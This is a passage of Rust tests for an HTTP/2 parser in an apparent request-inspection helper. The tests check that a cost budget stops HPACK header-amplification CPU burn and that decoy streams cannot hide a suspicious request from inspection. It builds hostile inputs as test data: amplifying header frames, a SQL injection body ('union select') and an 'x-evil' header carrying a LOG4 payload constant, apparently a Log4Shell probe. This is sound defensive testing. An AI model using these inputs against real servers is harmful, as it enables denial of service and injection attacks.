        blk.push(0x40);
        blk.extend(int(0, 7, 5));
        blk.extend_from_slice(b"x-pad");
        blk.extend(int(0, 7, 3800));
        blk.extend(std::iter::repeat(b'a').take(3800));
        frame(1, 0x4 | 0x1, sid, &blk)
    }

    /// a head of 9 + 10 bytes on the wire that names that entry eight times: about 30 KB of decoded fields
    fn decoy(sid: u32, end_stream: bool) -> Vec<u8> {
        let mut blk = vec![0x82, 0x84];
        blk.extend(std::iter::repeat(0xBE).take(8));
        frame(1, 0x4 | if end_stream { 1 } else { 0 }, sid, &blk)
    }

    fn cpu_ns() -> u64 {
        crate::pipeline::thread_cpu_ns()
    }

    /// The reviewer's amplification: 785 KB on the wire took 12 s of CPU (release build) and switched the helper off. The work is bounded
    /// now by the cost budget: the connection is given up as a gap after a fixed number of decoded bytes, whatever follows.
    #[test]
    fn a_wire_of_tiny_heads_cannot_burn_cpu() {
        reset_global_cost();
        let mut c = Conn::new();
        let mut out = Vec::new();
        let mut raw = preface_and_settings();
        raw.extend(seed(1));
        let mut sid = 3u32;
        while raw.len() < 785_000 {
            raw.extend(decoy(sid, true));
            sid += 2;
        }
        let t0 = cpu_ns();
        for piece in raw.chunks(4000) {
            let _ = c.feed(piece, &mut out);
        }
        let took_ms = (cpu_ns() - t0) / 1_000_000;
        assert!(c.is_dead(), "the connection is given up");
        assert_eq!(c.cost_gaps, 1);
        // the decoded bytes are bounded by the bucket (cap + what the clock refills while the test runs), not by the wire
        assert!(c.decoded_bytes <= (CONN_COST_CAP + CONN_COST_RATE) as u64, "decoded {}", c.decoded_bytes);
        assert!(took_ms < 1000, "{took_ms} ms of CPU for 785 KB");
    }

    /// the helper-wide bucket: many connections, each inside its own budget, still cannot spend more than a fixed amount together
    #[test]
    fn many_connections_share_one_helper_budget() {
        reset_global_cost();
        let mut gaps = 0;
        let mut decoded = 0u64;
        for _ in 0..200 {
            let mut c = Conn::new();
            let mut out = Vec::new();
            let mut raw = preface_and_settings();
            raw.extend(seed(1));
            for i in 0..12u32 {
                raw.extend(decoy(3 + 2 * i, true));
            }
            let _ = c.feed(&raw, &mut out);
            gaps += c.cost_gaps;
            decoded += c.decoded_bytes;
        }
        assert!(gaps > 100, "most of the connections ran into the helper budget: {gaps}");
        assert!(decoded <= (GLOBAL_COST_CAP + GLOBAL_COST_RATE) as u64, "{decoded}");
    }

    /// ordinary traffic is far inside the budget
    #[test]
    fn ordinary_requests_do_not_touch_the_budget() {
        reset_global_cost();
        let mut c = Conn::new();
        let mut out = Vec::new();
        let mut raw = preface_and_settings();
        for i in 0..300u32 {
            raw.extend(headers(1 + 2 * i, true, &[(":method", "GET"), (":path", "/a"), (":authority", "a.example"), ("user-agent", "Mozilla/5.0 (X11; Linux x86_64)"), ("cookie", &"c".repeat(100))]));
        }
        c.feed(&raw, &mut out).unwrap();
        assert_eq!(out.len(), 300);
        assert_eq!(c.cost_gaps, 0);
    }

    /// F2: the head of a POST was dropped when nine decoy streams stood in front of it in the same call
    #[test]
    fn decoy_streams_cannot_push_a_head_out() {
        for decoys in [0u32, 4, 8, 9, 12] {
            reset_global_cost();
            let mut c = Conn::new();
            let mut out = Vec::new();
            let mut raw = preface_and_settings();
            raw.extend(seed(1));
            for i in 0..decoys {
                raw.extend(decoy(3 + 2 * i, false));
            }
            raw.extend(headers(101, false, &[(":method", "POST"), (":path", "/"), ("x-evil", LOG4)]));
            c.feed(&raw, &mut out).unwrap();
            let early = c.take_early();
            assert_eq!(early.len() as u32, decoys + 1, "decoys {decoys}: every head is judged");
            assert!(early.iter().any(|r| r.header("x-evil").is_some()), "decoys {decoys}");
            // and the body of the real stream is followed (the pending limit does not count the heads waiting for the judge)
            let mut tail = frame(0, 1, 101, b"q=1 union select 1,2,3");
            out.clear();
            c.feed(&tail, &mut out).unwrap();
            tail.clear();
            assert_eq!(out.len(), 1, "decoys {decoys}: the body of the real stream is kept");
            assert!(out[0].body.starts_with(b"q=1 union"));
        }
    }

    /// F2: a connection given up (budget, protocol error) hands out the heads it had judged ahead before it ended
    #[test]
    fn a_connection_that_ends_still_hands_out_its_heads() {
        reset_global_cost();
        let mut c = Conn::new();
        let mut out = Vec::new();
        let mut raw = preface_and_settings();
        raw.extend(headers(1, false, &[(":method", "POST"), (":path", "/"), ("x-evil", LOG4)]));
        raw.extend(frame(5, 0, 1, b"x")); // push promise from a client: a protocol error ends the connection
        assert!(c.feed(&raw, &mut out).is_err());
        let early = c.take_early();
        assert_eq!(early.len(), 1);
        assert_eq!(early[0].header("x-evil"), Some(LOG4));
    }
}
